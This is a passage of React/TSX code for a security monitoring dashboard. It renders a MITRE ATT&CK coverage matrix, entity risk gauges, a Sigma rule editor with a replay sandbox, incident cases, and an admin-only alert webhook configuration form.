          <div
            className="sbx-panel sbx-section-dim"
            data-refreshing={mitreLoading && mitre !== null ? 'true' : 'false'}
          >
            <div className="sbx-panel-header">
              <div style={{ display: 'flex', alignItems: 'center', gap: 8 }}>
                <span className="sbx-panel-title">MITRE ATT&amp;CK matrix</span>
                {mitreLoading && <SectionSpinner label="Loading" />}
              </div>
              <div style={{ display: 'flex', gap: 8 }}>
                <span className="sbx-badge sbx-badge-critical">Active Signal</span>
                <span className="sbx-badge sbx-badge-ok">Covered by Rule</span>
              </div>
            </div>
            <div className="sbx-panel-body">
              <div
                ref={mitreViewportRef}
                className="sbx-mitre-viewport"
                data-testid="mitre-matrix-scroll"
                data-has-inspector={selectedMitreCell ? 'true' : 'false'}
              >
                {mitre === null && mitreLoading ? (
                  <div className="sbx-mitre-grid" aria-busy="true">
                    {Array.from({ length: 8 }, (_, colIdx) => (
                      <div key={colIdx} className="sbx-mitre-col" style={{ paddingBottom: 6 }}>
                        <div className="sbx-mitre-col-head">
                          <SkeletonBar width={54} height={10} />
                          <SkeletonBar width={110} height={13} style={{ marginTop: 4 }} />
                        </div>
                        {Array.from({ length: 4 + (colIdx % 3) }, (__, rowIdx) => (
                          <div key={rowIdx} style={{ margin: 6 }}>
                            <SkeletonBar width="100%" height={68} radius={5} />
                          </div>
                        ))}
                      </div>
                    ))}
                  </div>
                ) : (mitre?.tactics ?? []).length === 0 ? (
                  <div style={{ padding: 24, color: 'var(--text-muted)', textAlign: 'center' }}>
                    No MITRE tactics loaded.
                  </div>
                ) : (
                  <div className="sbx-mitre-grid">
                    {mitre!.tactics.map((tactic) => (
                      <div key={tactic.id} className="sbx-mitre-col">
                        <div className="sbx-mitre-col-head">
                          <div className="mono" style={{ fontSize: 10, color: 'var(--text-muted)' }}>
                            {tactic.id}
                          </div>
                          <div>{tactic.name}</div>
                        </div>
                        {tactic.techniques.map((tech) => {
                          const cls =
                            tech.active_signals > 0
                              ? 'active-alert'
                              : tech.rule_count > 0
                              ? 'covered'
                              : '';
                          const isSel = selectedMitreCell?.id === tech.id;
                          return (
                            <button
                              key={tech.id}
                              type="button"
                              data-testid={`mitre-cell-${tech.id}`}
                              className={`sbx-mitre-cell ${cls} ${isSel ? 'selected' : ''}`}
                              onClick={() => {
                                const nextCell = isSel ? null : tech;
                                setSelectedMitreCell(nextCell);
                                onSyncRoute?.({
                                  tab: 'mitre',
                                  technique: nextCell ? nextCell.id : null,
                                  replace: false,
                                });
                              }}
                            >
                              <div
                                style={{
                                  display: 'flex',
                                  justifyContent: 'space-between',
                                  alignItems: 'center',
                                  gap: 6,
                                  marginBottom: 4,
                                }}
                              >
                                <span
                                  className="mono"
                                  style={{ fontWeight: 600, fontSize: 11.5, flexShrink: 0 }}
                                >
                                  {tech.id}
                                </span>
                                {tech.active_signals > 0 && (
                                  <span
                                    className="sbx-badge sbx-badge-critical"
                                    style={{ flexShrink: 0 }}
                                    title={`${formatNumber(tech.active_signals, 0)} active signals`}
                                  >
                                    {formatCompactCount(tech.active_signals)} sig
                                  </span>
                                )}
                              </div>
                              <div style={{ fontSize: 11.5, marginBottom: 5 }}>{tech.name}</div>
                              <div
                                className="mono"
                                style={{ fontSize: 10.5, color: 'var(--text-muted)' }}
                              >
                                {formatCompactCount(tech.rule_count)} active{' '}
                                {tech.rule_count === 1 ? 'rule' : 'rules'}
                              </div>
                            </button>
                          );
                        })}
                      </div>
                    ))}
                  </div>
                )}
              </div>
            </div>
          </div>

          {selectedMitreCell && (
            <div key={selectedMitreCell.id} className="sbx-panel sbx-inspector-enter">
              <div className="sbx-panel-header">
                <span className="sbx-panel-title">
                  {selectedMitreCell.id}: {selectedMitreCell.name}
                </span>
                <div style={{ display: 'flex', gap: 8 }}>
                  <button
                    type="button"
                    className="sbx-btn sbx-btn-primary sbx-btn-xs"
                    onClick={() => {
                      setTechniqueFilter(selectedMitreCell.id);
                      switchTab('signals', false, { technique: selectedMitreCell.id });
                    }}
                  >
                    Filter Signals Queue by {selectedMitreCell.id}
                  </button>
                  <button
                    type="button"
                    className="sbx-btn sbx-btn-xs"
                    aria-label="Close technique focus"
                    onClick={() => {
                      setSelectedMitreCell(null);
                      onSyncRoute?.({ tab: 'mitre', technique: null, replace: true });
                    }}
                  >
                    <IconClose size={12} />
                  </button>
                </div>
              </div>
              <div className="sbx-panel-body mono" style={{ fontSize: 12 }}>
                <strong>{formatNumber(selectedMitreCell.rule_count, 0)}</strong>{' '}
                {selectedMitreCell.rule_count === 1 ? 'rule' : 'rules'} covering technique,{' '}
                <strong>{formatNumber(selectedMitreCell.active_signals, 0)}</strong> active{' '}
                {selectedMitreCell.active_signals === 1 ? 'signal' : 'signals'}
              </div>
            </div>
          )}
        </div>
      )}

      {/* 3. ENTITY RISK LEADERBOARD */}
      {tab === 'entities' && (
        <div
          key="entities"
          className="sbx-panel sbx-tab-stage sbx-section-dim"
          data-instant={tabInstant ? 'true' : 'false'}
          data-refreshing={entitiesLoading && entities !== null ? 'true' : 'false'}
        >
          <div className="sbx-panel-header">
            <span className="sbx-panel-title">Entity risk</span>
            {entitiesLoading && entities !== null && <SectionSpinner label="Loading" />}
          </div>
          <div
            className="sbx-panel-body"
            style={{
              display: 'grid',
              gridTemplateColumns: 'repeat(auto-fill, minmax(min(280px, 100%), 1fr))',
              gap: 12,
              minHeight: 160,
            }}
          >
            {entities === null && entitiesLoading ? (
              Array.from({ length: 4 }, (_, idx) => (
                <SkeletonBar key={idx} width="100%" height={134} radius={7} />
              ))
            ) : entityList.length === 0 ? (
              <div style={{ color: 'var(--text-muted)', fontSize: 12 }}>
                No elevated-risk entities.
              </div>
            ) : (
              entityList.map((ent) => {
                const clamped = Math.max(0, Math.min(100, ent.score));
                const angle = (clamped / 100) * Math.PI;
                const endX = 60 - 44 * Math.cos(angle);
                const endY = 58 - 44 * Math.sin(angle);
                const gaugeColor =
                  clamped >= 75
                    ? 'var(--sev-critical)'
                    : clamped >= 45
                    ? 'var(--sev-high)'
                    : 'var(--accent-cyan)';

                return (
                  <div
                    key={`${ent.entity_type}:${ent.entity_id}`}
                    className="sbx-fade-in"
                    style={{
                      background: 'var(--bg-canvas)',
                      border: '1px solid var(--border-hairline)',
                      borderRadius: 7,
                      padding: 12,
                      display: 'grid',
                      gap: 8,
                      minWidth: 0,
                      overflow: 'hidden',
                    }}
                  >
                    <div
                      style={{
                        display: 'flex',
                        justifyContent: 'space-between',
                        alignItems: 'center',
                        gap: 8,
                        minWidth: 0,
                      }}
                    >
                      <div style={{ minWidth: 0 }}>
                        <span className="sbx-badge sbx-badge-low">{ent.entity_type}</span>
                        <div
                          className="mono sbx-wrap-anywhere"
                          style={{ fontWeight: 600, fontSize: 13.5, marginTop: 4 }}
                        >
                          {ent.entity_id}
                        </div>
                        <div
                          className="mono"
                          style={{ fontSize: 11, color: 'var(--text-muted)' }}
                          title={`${formatNumber(ent.signal_count, 0)} correlated signals`}
                        >
                          {formatCompactCount(ent.signal_count)} correlated{' '}
                          {ent.signal_count === 1 ? 'signal' : 'signals'}
                        </div>
                      </div>

                      {/* SVG 0-100 Semicircular Risk Gauge */}
                      <svg viewBox="0 0 120 68" style={{ width: 112, height: 64, flexShrink: 0 }}>
                        <path
                          d="M 16 58 A 44 44 0 0 1 104 58"
                          fill="none"
                          stroke="var(--bg-elevated)"
                          strokeWidth={9}
                          strokeLinecap="round"
                        />
                        {clamped > 0 && (
                          <path
                            d={`M 16 58 A 44 44 0 0 1 ${endX.toFixed(1)} ${endY.toFixed(1)}`}
                            fill="none"
                            stroke={gaugeColor}
                            strokeWidth={9}
                            strokeLinecap="round"
                          />
                        )}
                        <text
                          x={60}
                          y={54}
                          textAnchor="middle"
                          fill={gaugeColor}
                          fontWeight={600}
                          fontSize={16}
                          fontFamily="var(--font-mono)"
                        >
                          {clamped.toFixed(1)}
                        </text>
                      </svg>
                    </div>

                    <div className="sbx-pill-row">
                      {(ent.recent_rules ?? []).map((r) => (
                        <span
                          key={r}
                          className="sbx-badge sbx-badge-high"
                          title={r}
                          style={{
                            maxWidth: '100%',
                            overflow: 'hidden',
                            textOverflow: 'ellipsis',
                            display: 'inline-block',
                          }}
                        >
                          {r}
                        </span>
                      ))}
                    </div>

                    <div
                      style={{
                        display: 'flex',
                        justifyContent: 'space-between',
                        alignItems: 'center',
                      }}
                    >
                      <span className="mono" style={{ fontSize: 10.5, color: 'var(--text-muted)' }}>
                        Last seen: {formatNsTimestamp(ent.last_seen_ts)}
                      </span>
                      <button
                        type="button"
                        className="sbx-btn sbx-btn-xs"
                        onClick={() =>
                          onPivotExplorer(
                            `logs | search "${ent.entity_id}" | sort by timestamp desc | limit 200`
                          )
                        }
                      >
                        Investigate
                      </button>
                    </div>
                  </div>
                );
              })
            )}
          </div>
        </div>
      )}

      {/* 4. RULE STUDIO & LIVE REPLAY SANDBOX */}
      {tab === 'rules' && (
        <div
          key="rules"
          className="sbx-rules-split sbx-tab-stage"
          data-instant={tabInstant ? 'true' : 'false'}
        >
          <div
            className="sbx-panel sbx-split-pane sbx-section-dim"
            data-refreshing={rulesLoading && rules !== null ? 'true' : 'false'}
          >
            <div className="sbx-panel-header">
              <span className="sbx-panel-title">
                Detection rules ({rules === null && rulesLoading ? '…' : ruleList.length})
              </span>
            </div>
            <div className="sbx-split-scroll" style={{ minHeight: 200 }}>
              {rules === null && rulesLoading ? (
                <ListSkeleton rows={4} />
              ) : (
                ruleList.map((r, rIdx) => (
                  <button
                    key={r.id}
                    type="button"
                    className={`sbx-list-item ${ruleYaml === r.yaml_body ? 'active' : ''}`}
                    onClick={() => {
                      userEditedYamlRef.current = false;
                      setSelectedRuleId(r.id);
                      setRuleYaml(r.yaml_body);
                      onSyncRoute?.({ tab: 'rules', ruleId: r.id, replace: false });
                    }}
                    onKeyDown={(e) => {
                      if (e.key === 'ArrowDown' && rIdx + 1 < ruleList.length) {
                        e.preventDefault();
                        userEditedYamlRef.current = false;
                        const nxt = ruleList[rIdx + 1];
                        setSelectedRuleId(nxt.id);
                        setRuleYaml(nxt.yaml_body);
                        onSyncRoute?.({ tab: 'rules', ruleId: nxt.id, replace: true });
                        (e.currentTarget.nextElementSibling as HTMLElement | null)?.focus();
                      } else if (e.key === 'ArrowUp' && rIdx > 0) {
                        e.preventDefault();
                        userEditedYamlRef.current = false;
                        const prv = ruleList[rIdx - 1];
                        setSelectedRuleId(prv.id);
                        setRuleYaml(prv.yaml_body);
                        onSyncRoute?.({ tab: 'rules', ruleId: prv.id, replace: true });
                        (e.currentTarget.previousElementSibling as HTMLElement | null)?.focus();
                      }
                    }}
                  >
                    <div style={{ fontWeight: 600, fontSize: 12 }}>{r.title}</div>
                    <div style={{ display: 'flex', gap: 5, marginTop: 5, flexWrap: 'wrap' }}>
                      <span className={`sbx-badge sbx-badge-${severityRank(r.level)}`}>
                        {r.level}
                      </span>
                      <span className="sbx-badge sbx-badge-low">{r.type}</span>
                      {r.builtin && <span className="sbx-badge sbx-badge-ok">builtin</span>}
                    </div>
                  </button>
                ))
              )}
            </div>
          </div>

          <div className="sbx-panel sbx-split-pane">
            <div className="sbx-panel-header">
              <span className="sbx-panel-title">Sigma rule &amp; replay sandbox</span>
              <div style={{ display: 'flex', gap: 8, flexWrap: 'wrap' }}>
                <button
                  type="button"
                  className="sbx-btn sbx-btn-xs"
                  onClick={handleLoadSampleAttack}
                >
                  Load Sample Attack Fixtures
                </button>
                <button
                  type="button"
                  className="sbx-btn sbx-btn-xs"
                  onClick={() => void handleSaveRule()}
                >
                  Save Rule
                </button>
                <button
                  type="button"
                  className="sbx-btn sbx-btn-primary sbx-btn-xs"
                  onClick={() => void handleRunReplay()}
                  disabled={replaying}
                >
                  <IconPlay size={12} /> {replaying ? 'Replaying…' : 'Run Replay'}
                </button>
              </div>
            </div>

            <div
              className="sbx-panel-body sbx-split-scroll"
              style={{ display: 'grid', alignContent: 'start', gap: 10 }}
            >
                <label style={{ display: 'grid', gap: 4 }}>
                  <span style={{ fontSize: 11.5, fontWeight: 500, color: 'var(--text-secondary)' }}>
                    Sigma rule YAML
                  </span>
                  <textarea
                    aria-label="Sigma Rule YAML"
                    className="sbx-textarea mono"
                    rows={11}
                    value={ruleYaml}
                    onChange={(e) => {
                      userEditedYamlRef.current = true;
                      setRuleYaml(e.target.value);
                    }}
                  />
                </label>

                <div className="sbx-two-col">
                  <label style={{ display: 'grid', gap: 4 }}>
                    <span
                      style={{ fontSize: 11.5, fontWeight: 500, color: 'var(--text-secondary)' }}
                    >
                      Sample spans (JSON)
                    </span>
                    <textarea
                      aria-label="Sample Spans JSON"
                      className="sbx-textarea mono"
                      rows={6}
                      value={spansJson}
                      onChange={(e) => setSpansJson(e.target.value)}
                    />
                  </label>
                  <label style={{ display: 'grid', gap: 4 }}>
                    <span
                      style={{ fontSize: 11.5, fontWeight: 500, color: 'var(--text-secondary)' }}
                    >
                      Sample logs (JSON)
                    </span>
                    <textarea
                      aria-label="Sample Logs JSON"
                      className="sbx-textarea mono"
                      rows={6}
                      value={logsJson}
                      onChange={(e) => setLogsJson(e.target.value)}
                    />
                  </label>
                </div>

                {replayResult && (
                  <div
                    className="sbx-inspector-enter"
                    style={{
                      padding: 12,
                      borderRadius: 6,
                      background: 'var(--bg-canvas)',
                      border: '1px solid var(--border-strong)',
                      display: 'grid',
                      gap: 8,
                    }}
                  >
                    <div style={{ display: 'flex', alignItems: 'center', gap: 6 }}>
                      <span
                        className={`sbx-badge ${
                          replayResult.valid ? 'sbx-badge-ok' : 'sbx-badge-high'
                        }`}
                      >
                        {replayResult.valid ? 'Valid YAML' : 'Invalid rule'}
                      </span>
                      <span
                        className={`sbx-badge ${
                          replayResult.matched_count > 0 ? 'sbx-badge-critical' : 'sbx-badge-low'
                        }`}
                      >
                        {replayResult.matched_count} matched
                      </span>
                    </div>

                    {(replayResult.diagnostics ?? []).length > 0 && (
                      <div>
                        <div style={{ fontSize: 11.5, color: 'var(--text-muted)', marginBottom: 4 }}>
                          Correlation diagnostics
                        </div>
                        <ul className="mono" style={{ margin: 0, paddingLeft: 18, fontSize: 11.5 }}>
                          {replayResult.diagnostics.map((d, idx) => (
                            <li key={idx} style={{ marginBottom: 3, color: 'var(--accent-cyan)' }}>
                              {d}
                            </li>
                          ))}
                        </ul>
                      </div>
                    )}

                    {(replayResult.signals ?? []).map((sig) => (
                      <div
                        key={sig.id}
                        style={{
                          padding: '8px 10px',
                          borderRadius: 5,
                          background: 'var(--sev-critical-dim)',
                          border: '1px solid rgba(244, 63, 94, 0.4)',
                        }}
                      >
                        <div style={{ fontWeight: 600 }}>{sig.rule_title}</div>
                        <div className="mono" style={{ fontSize: 11.5 }}>
                          {sig.summary}
                        </div>
                      </div>
                    ))}
                  </div>
                )}
            </div>
          </div>
        </div>
      )}

      {/* 5. INVESTIGATION CASEBOARD */}
      {tab === 'cases' && (
        <div
          key="cases"
          className="sbx-traces-split sbx-tab-stage"
          data-instant={tabInstant ? 'true' : 'false'}
        >
          <div
            className="sbx-panel sbx-split-pane sbx-section-dim"
            data-refreshing={casesLoading && cases !== null ? 'true' : 'false'}
          >
            <div className="sbx-panel-header">
              <span className="sbx-panel-title">
                Incident cases ({cases === null && casesLoading ? '…' : caseList.length})
              </span>
            </div>
            <div className="sbx-split-scroll" style={{ minHeight: 180 }}>
              {cases === null && casesLoading ? (
                <ListSkeleton rows={4} />
              ) : caseList.length === 0 ? (
                <div style={{ padding: 24, textAlign: 'center', color: 'var(--text-muted)' }}>
                  No incident cases open.
                </div>
              ) : (
                caseList.map((c, cIdx) => (
                  <button
                    key={c.id}
                    type="button"
                    className={`sbx-list-item ${selectedCaseId === c.id ? 'active' : ''}`}
                    onClick={() => {
                      setSelectedCaseId(c.id);
                      onSyncRoute?.({ tab: 'cases', caseId: c.id, replace: false });
                    }}
                    onKeyDown={(e) => {
                      if (e.key === 'ArrowDown' && cIdx + 1 < caseList.length) {
                        e.preventDefault();
                        const nxt = caseList[cIdx + 1].id;
                        setSelectedCaseId(nxt);
                        onSyncRoute?.({ tab: 'cases', caseId: nxt, replace: true });
                        (e.currentTarget.nextElementSibling as HTMLElement | null)?.focus();
                      } else if (e.key === 'ArrowUp' && cIdx > 0) {
                        e.preventDefault();
                        const prv = caseList[cIdx - 1].id;
                        setSelectedCaseId(prv);
                        onSyncRoute?.({ tab: 'cases', caseId: prv, replace: true });
                        (e.currentTarget.previousElementSibling as HTMLElement | null)?.focus();
                      }
                    }}
                  >
                    <div style={{ fontWeight: 600 }}>{c.title}</div>
                    <div style={{ display: 'flex', gap: 6, marginTop: 5 }}>
                      <span className={`sbx-badge sbx-badge-${severityRank(c.severity)}`}>
                        {c.severity}
                      </span>
                      <span className="sbx-badge sbx-badge-low">{c.status}</span>
                    </div>
                  </button>
                ))
              )}
            </div>
          </div>

          <div
            className="sbx-panel sbx-split-pane sbx-section-dim"
            data-refreshing={caseDetailLoading && caseDetail !== null ? 'true' : 'false'}
          >
            {(caseDetailLoading || casesLoading) && !caseDetail ? (
              <div
                className="sbx-panel-body sbx-split-scroll"
                style={{ display: 'grid', alignContent: 'start', gap: 12 }}
              >
                <SkeletonBar width="55%" height={18} />
                <SkeletonBar width="80%" height={13} />
                <SkeletonBar width="100%" height={72} radius={6} />
              </div>
            ) : !caseDetail ? (
              <div
                className="sbx-split-scroll"
                style={{ padding: 26, color: 'var(--text-muted)', textAlign: 'center' }}
              >
                Select an investigation case to inspect linked signals, traces, IOCs, and analyst timeline.
              </div>
            ) : (
              <div
                key={caseDetail.case.id}
                className="sbx-panel-body sbx-split-scroll sbx-fade-in"
                style={{ display: 'grid', alignContent: 'start', gap: 12 }}
              >
                <div
                  style={{
                    display: 'flex',
                    justifyContent: 'space-between',
                    gap: 10,
                    flexWrap: 'wrap',
                  }}
                >
                  <div>
                    <h3 style={{ margin: 0, fontSize: 15 }}>{caseDetail.case.title}</h3>
                    <div style={{ fontSize: 12, color: 'var(--text-secondary)', marginTop: 3 }}>
                      {caseDetail.case.description}
                    </div>
                  </div>
                  <div style={{ display: 'flex', gap: 6, flexWrap: 'wrap' }}>
                    {(
                      [
                        { id: 'open', label: 'Open' },
                        { id: 'investigating', label: 'Investigating' },
                        { id: 'resolved', label: 'Resolved' },
                        { id: 'false_positive', label: 'False positive' },
                      ] as Array<{ id: CaseStatus; label: string }>
                    ).map((st) => (
                      <button
                        key={st.id}
                        type="button"
                        className={`sbx-btn sbx-btn-xs ${
                          caseDetail.case.status === st.id ? 'sbx-btn-primary' : ''
                        }`}
                        onClick={() => void handleCaseStatus(caseDetail.case.id, st.id)}
                      >
                        {st.label}
                      </button>
                    ))}
                  </div>
                </div>

                <div style={{ display: 'flex', gap: 8, flexWrap: 'wrap', alignItems: 'center' }}>
                  {(caseDetail.case.ioc_tags ?? []).map((ioc) => (
                    <span key={ioc} className="sbx-badge sbx-badge-critical">
                      IOC {ioc}
                    </span>
                  ))}
                  {(caseDetail.case.trace_ids ?? []).map((tid) => (
                    <button
                      key={tid}
                      type="button"
                      className="sbx-btn sbx-btn-xs mono"
                      onClick={() => onJumpToTrace(tid)}
                    >
                      Linked Trace {tid.slice(0, 10)}…
                    </button>
                  ))}
                </div>

                <div
                  style={{
                    borderTop: '1px solid var(--border-hairline)',
                    paddingTop: 10,
                    display: 'grid',
                    gap: 8,
                  }}
                >
                  <div className="sbx-panel-title">Analyst timeline</div>
                  {caseDetail.comments.map((cmt) => (
                    <div
                      key={cmt.id}
                      style={{
                        padding: '8px 10px',
                        background: 'var(--bg-canvas)',
                        border: '1px solid var(--border-hairline)',
                        borderRadius: 5,
                      }}
                    >
                      <div className="mono" style={{ fontSize: 11, color: 'var(--text-muted)' }}>
                        {cmt.author} ({formatNsTimestamp(cmt.created_at)})
                      </div>
                      <div style={{ marginTop: 3 }}>{cmt.body}</div>
                    </div>
                  ))}

                  <form onSubmit={handleAddComment} style={{ display: 'flex', gap: 8, flexWrap: 'wrap' }}>
                    <label htmlFor="sbx-case-note-input" className="sr-only">
                      Add case note
                    </label>
                    <input
                      id="sbx-case-note-input"
                      aria-label="Add case note"
                      className="sbx-input"
                      style={{ flex: '1 1 180px' }}
                      placeholder="Add case note..."
                      value={commentText}
                      onChange={(e) => setCommentText(e.target.value)}
                    />
                    <button type="submit" className="sbx-btn sbx-btn-primary">
                      Post Note
                    </button>
                  </form>
                </div>
              </div>
            )}
          </div>
        </div>
      )}

      {/* 6. ALERT WEBHOOKS (Admin-Only Masked Destinations) */}
      {tab === 'webhooks' && (
        <div
          key="webhooks"
          className="sbx-panel sbx-tab-stage"
          data-instant={tabInstant ? 'true' : 'false'}
        >
          <div className="sbx-panel-header">
            <span className="sbx-panel-title">Outbound Alert Webhooks</span>
            <div style={{ display: 'flex', alignItems: 'center', gap: 8 }}>
              <span className="mono" style={{ fontSize: 11, color: 'var(--text-muted)' }}>
                Slack · Discord · PagerDuty · Generic HMAC-SHA256
              </span>
              {onOpenSettings && (
                <button
                  type="button"
                  className="sbx-btn sbx-btn-xs"
                  onClick={() => onOpenSettings('alerts')}
                >
                  Open in Settings
                </button>
              )}
            </div>
          </div>

          <div className="sbx-panel-body" style={{ display: 'grid', gap: 14 }}>
            {webhooksForbidden ? (
              <div
                data-testid="siem-webhooks-readonly-lock"
                className="sbx-readonly-notice"
              >
                <strong>Admin access required.</strong> Alert webhook destinations and bearer URLs
                are restricted to authenticated admin sessions.
              </div>
            ) : (
              <>
                {whError && <div className="sbx-toast">{whError}</div>}

                <div className="sbx-table-wrap sbx-table-scroll-sm">
                  <table className="sbx-table sbx-table-compact">
                    <thead>
                      <tr>
                        <th>Name</th>
                        <th>Provider</th>
                        <th>Masked URL</th>
                        <th>Severity</th>
                        <th>Events</th>
                        <th>Last Delivery</th>
                        <th />
                      </tr>
                    </thead>
                    <tbody>
                      {webhooksLoading && webhooks === null ? (
                        <TableSkeleton columns={7} rows={3} />
                      ) : (webhooks ?? []).length === 0 ? (
                        <tr>
                          <td
                            colSpan={7}
                            style={{ textAlign: 'center', color: 'var(--text-muted)', padding: 18 }}
                          >
                            No outbound alert webhooks configured yet.
                          </td>
                        </tr>
                      ) : (
                        (webhooks ?? []).map((hook) => (
                          <tr key={hook.id}>
                            <td style={{ fontWeight: 500 }}>{hook.name}</td>
                            <td>
                              <span className="sbx-badge sbx-badge-low mono">
                                {hook.provider.toUpperCase()}
                              </span>
                            </td>
                            <td className="mono" style={{ fontSize: 11.5 }}>
                              {hook.url}
                            </td>
                            <td>
                              <span className="sbx-badge sbx-badge-high">
                                {hook.min_severity.toUpperCase()}
                              </span>
                            </td>
                            <td className="mono" style={{ fontSize: 11, color: 'var(--text-secondary)' }}>
                              {(hook.events ?? []).join(', ')}
                            </td>
                            <td className="mono" style={{ fontSize: 11 }}>
                              {whTestResult[hook.id] ? (
                                <span
                                  style={{
                                    color: whTestResult[hook.id].ok
                                      ? 'var(--sev-ok)'
                                      : 'var(--sev-critical)',
                                  }}
                                >
                                  {whTestResult[hook.id].text}
                                </span>
                              ) : hook.last_status_code ? (
                                <span
                                  style={{
                                    color:
                                      hook.last_status_code >= 200 && hook.last_status_code < 300
                                        ? 'var(--sev-ok)'
                                        : 'var(--sev-critical)',
                                  }}
                                >
                                  HTTP {hook.last_status_code}
                                </span>
                              ) : (
                                <span style={{ color: 'var(--text-muted)' }}>Never sent</span>
                              )}
                            </td>
                            <td>
                              <div style={{ display: 'flex', gap: 6, justifyContent: 'flex-end' }}>
                                <button
                                  type="button"
                                  className="sbx-btn sbx-btn-xs"
                                  disabled={whBusy}
                                  onClick={() => void handleTestWebhook(hook.id)}
                                >
                                  Send Test Sitrep
                                </button>
                                <button
                                  type="button"
                                  className="sbx-btn sbx-btn-xs"
                                  disabled={whBusy}
                                  onClick={() => void handleDeleteWebhook(hook.id)}
                                >
                                  Delete
                                </button>
                              </div>
                            </td>
                          </tr>
                        ))
                      )}
                    </tbody>
                  </table>
                </div>

                <form
                  onSubmit={(e) => void handleCreateWebhook(e)}
                  style={{
                    display: 'grid',
                    gridTemplateColumns: 'repeat(auto-fit, minmax(min(210px, 100%), 1fr))',
                    gap: 10,
                    borderTop: '1px solid var(--border-hairline)',
                    paddingTop: 12,
                  }}
                >
                  <label style={{ display: 'grid', gap: 4 }}>
                    <span style={{ fontSize: 11.5, color: 'var(--text-secondary)' }}>Webhook Name</span>
                    <input
                      aria-label="Webhook Name"
                      className="sbx-input"
                      required
                      placeholder="SOC Slack"
                      value={whName}
                      onChange={(e) => setWhName(e.target.value)}
                    />
                  </label>

                  <label style={{ display: 'grid', gap: 4 }}>
                    <span style={{ fontSize: 11.5, color: 'var(--text-secondary)' }}>Provider</span>
                    <Select
                      ariaLabel="Webhook Provider"
                      value={whProvider}
                      options={[
                        { value: 'slack', label: 'Slack (Block Kit)' },
                        { value: 'discord', label: 'Discord (Embed)' },
                        { value: 'pagerduty', label: 'PagerDuty (Events v2)' },
                        { value: 'generic', label: 'Generic (HMAC-SHA256)' },
                      ]}
                      onChange={(val) => setWhProvider(val as WebhookProvider)}
                    />
                  </label>

                  <label style={{ display: 'grid', gap: 4 }}>
                    <span style={{ fontSize: 11.5, color: 'var(--text-secondary)' }}>Destination URL</span>
                    <input
                      aria-label="Destination URL"
                      className="sbx-input mono"
                      required
                      placeholder="https://hooks.slack.com/services/..."
                      value={whUrl}
                      onChange={(e) => setWhUrl(e.target.value)}
                    />
                  </label>

                  <label style={{ display: 'grid', gap: 4 }}>
                    <span style={{ fontSize: 11.5, color: 'var(--text-secondary)' }}>
                      Min Severity
                    </span>
                    <Select
                      ariaLabel="Webhook Min Severity"
                      value={whMinSev}
                      options={[
                        { value: 'critical', label: 'Critical' },
                        { value: 'high', label: 'High' },
                        { value: 'medium', label: 'Medium' },
                        { value: 'low', label: 'Low' },
                      ]}
                      onChange={setWhMinSev}
                    />
                  </label>

                  <label style={{ display: 'grid', gap: 4 }}>
                    <span style={{ fontSize: 11.5, color: 'var(--text-secondary)' }}>
                      Signing Secret / Routing Key (optional)
                    </span>
                    <input
                      aria-label="Webhook Secret"
                      type="password"
                      className="sbx-input mono"
                      placeholder="HMAC secret or PagerDuty routing key"
                      value={whSecret}
                      onChange={(e) => setWhSecret(e.target.value)}
                    />
                  </label>

                  <div style={{ gridColumn: '1 / -1', display: 'flex', alignItems: 'center', justifyContent: 'space-between', gap: 10, flexWrap: 'wrap' }}>
                    <div style={{ display: 'flex', gap: 12, flexWrap: 'wrap', alignItems: 'center' }}>
                      {(
                        [
                          { id: 'attack_story', label: 'Attack Stories' },
                          { id: 'behavioral_anomaly', label: 'Behavioral Anomalies' },
                          { id: 'ci_gate_failed', label: 'CI Gate Failures' },
                          { id: 'signal', label: 'SIEM Signals' },
                        ] as const
                      ).map((ev) => (
                        <label
                          key={ev.id}
                          style={{ display: 'inline-flex', alignItems: 'center', gap: 5, fontSize: 12, cursor: 'pointer' }}
                        >
                          <input
                            type="checkbox"
                            checked={whEvents.includes(ev.id)}
                            onChange={() => toggleWhEvent(ev.id)}
                          />
                          <span>{ev.label}</span>
                        </label>
                      ))}
                    </div>

                    <button
                      type="submit"
                      className="sbx-btn sbx-btn-primary"
                      disabled={whBusy}
                    >
                      Add Webhook
                    </button>
                  </div>
                </form>
              </>
            )}
          </div>
        </div>
      )}

      {/* Promote-to-Case Modal */}
      <Modal
        open={Boolean(promoteSignal)}
        onClose={() => setPromoteSignal(null)}
        ariaLabel="Promote Signal to Case"
        width="min(520px, 94vw)"
      >
        <div className="sbx-panel-header">
          <span className="sbx-panel-title">Promote signal to case</span>
          <button
            type="button"
            className="sbx-btn sbx-btn-xs"
            aria-label="Close dialog"
            onClick={() => setPromoteSignal(null)}
          >
            <IconClose size={12} />
          </button>
        </div>
        <form
          onSubmit={handlePromoteSubmit}
          className="sbx-panel-body"
          style={{ display: 'grid', gap: 10 }}
        >
          <label style={{ display: 'grid', gap: 4 }}>
            <span style={{ fontSize: 11.5, color: 'var(--text-secondary)' }}>Case title</span>
            <input
              className="sbx-input"
              required
              value={caseTitle}
              onChange={(e) => setCaseTitle(e.target.value)}
            />
          </label>
          <label style={{ display: 'grid', gap: 4 }}>
            <span style={{ fontSize: 11.5, color: 'var(--text-secondary)' }}>Assignee</span>
            <input
              className="sbx-input mono"
              value={caseAssignee}
              onChange={(e) => setCaseAssignee(e.target.value)}
            />
          </label>
          <label style={{ display: 'grid', gap: 4 }}>
            <span style={{ fontSize: 11.5, color: 'var(--text-secondary)' }}>Description</span>
            <textarea
              className="sbx-textarea"
              rows={3}
              value={caseDesc}
              onChange={(e) => setCaseDesc(e.target.value)}
            />
          </label>
          <div style={{ display: 'flex', justifyContent: 'flex-end', gap: 8 }}>
            <button
              type="button"
              className="sbx-btn"
              onClick={() => setPromoteSignal(null)}
            >
              Cancel
            </button>
            <button type="submit" className="sbx-btn sbx-btn-primary">
              Create Case
            </button>
          </div>
        </form>
      </Modal>
    </div>
  );
}
